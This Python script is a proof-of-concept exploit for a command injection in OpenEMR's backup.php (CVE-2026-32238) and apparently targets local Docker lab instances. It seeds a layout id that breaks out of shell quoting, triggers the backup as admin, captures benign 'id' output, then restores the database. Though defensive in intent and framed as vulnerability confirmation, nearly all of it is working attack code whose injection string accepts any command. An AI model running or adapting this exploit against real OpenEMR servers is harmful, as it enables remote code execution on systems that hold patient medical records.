#!/usr/bin/env python3
"""
CVE-2026-32238 - OpenEMR < 8.0.0.2 backup.php command injection (BENIGN confirm, snapshot/restore)

interface/main/backup.php (form_step=102) builds a shell command that embeds a layout id taken
from POST form_sel_layouts[] after passing it through add_escape_custom() (SQL escaping ONLY -
no shell escaping) into a single-quoted mysqldump --where clause. A stored layout id containing
a single quote breaks out of the shell quoting -> arbitrary command execution as the web user.
The id must exist in layout_group_properties.grp_form_id (whitelist), i.e. it is stored data
(CWE-78, authenticated admin/super).

BENIGN confirm (user mandate: RCE proven with `id` only, never a harmful payload):
  snapshot layout_group_properties -> seed ONE throwaway row whose grp_form_id is a payload that
  runs `id > /tmp/<marker>` -> trigger backup form_step=102 as admin -> read the benign `id`
  output from the temp file (proves code exec as the web user) -> restore the table (drop the
  seeded row) -> delete the temp file. No harmful command is ever run; the DB is rolled back.

Run: AMENDER_PASSWORD=pass python3 data/pocs/synth_cve_2026_32238.py --target http://127.0.0.1:8085
"""
import argparse, os, sys, subprocess
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "src"))
import db_snapshot as dbs
from _amender_lib import session_login, get_csrf

APP = {8085: "openemr-800src-app", 8081: "openemr-lab-704-openemr-1", 8083: "openemr-800-lab-openemr-1"}
OUT = "/tmp/am32238"  # grp_form_id is varchar(31); keep the payload short
# stored grp_form_id: the single quote breaks the shell single-quote; trailing ;# comments the rest
PAYLOAD = "A';id>" + OUT + ";#"


def dexec(c, cmd):
    return subprocess.run(["docker", "exec", "-i", c, "sh", "-lc", cmd],
                          capture_output=True, text=True, timeout=120)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", default="http://127.0.0.1:8085")
    ap.add_argument("--user", default="admin")
    ap.add_argument("--password", default=os.environ.get("AMENDER_PASSWORD", "pass"))
    ap.add_argument("--site", default="default")
    ap.add_argument("--probe-file", dest="probe_file", default="")
    a, _ = ap.parse_known_args()
    port = int(a.target.rsplit(":", 1)[1].split("/")[0])
    c = APP[port]; dbc = dbs.DB_CONTAINER[port]

    dexec(c, f"rm -f {OUT}")
    # snapshot the ORIGINAL table first, THEN seed the throwaway row, so restore() rolls the
    # seed away and returns the table to its exact prior state.
    dbs.snapshot(port, ["layout_group_properties"])
    # SQL-escape the payload's quote for the direct INSERT (the app stores it via add_escape_custom).
    sql_pl = PAYLOAD.replace("\\", "\\\\").replace("'", "\\'")
    dbs._sh(dbc, "mysql -uroot -proot openemr -e " + dbs._q(
        f"INSERT INTO layout_group_properties "
        f"(grp_form_id, grp_group_id, grp_title, grp_subtitle, grp_mapping, "
        f" grp_issue_type, grp_aco_spec, grp_services, grp_products, grp_diags) "
        f"VALUES ('{sql_pl}', 'AMN32238', 'AMNDR', '', '', '', '', '', '', '')"))
    try:
        sess = session_login(a.target, a.site, a.user, a.password)
        if sess is None:
            print("[-] admin login failed"); return 2
        tok = get_csrf(sess, a.target, a.site)
        sess.post(a.target + "/interface/main/backup.php", params={"site": a.site},
                  data={"csrf_token_form": tok, "form_step": "102",
                        "form_sel_layouts[]": PAYLOAD, "form_status": ""},
                  timeout=60, verify=False)
        out = dexec(c, f"cat {OUT} 2>/dev/null").stdout.strip()
        print(f"[proof] benign `id` output from injected backup command: {out!r}")
        ok = "uid=" in out
        if ok:
            print("[+] CVE-2026-32238 CONFIRMED - command injection in backup.php (benign id only).")
        else:
            print("[-] not confirmed - no id output captured")
        return 0 if ok else 2
    finally:
        dbs.restore(port, ["layout_group_properties"])
        dexec(c, f"rm -f {OUT}")


if __name__ == "__main__":
    sys.exit(main())
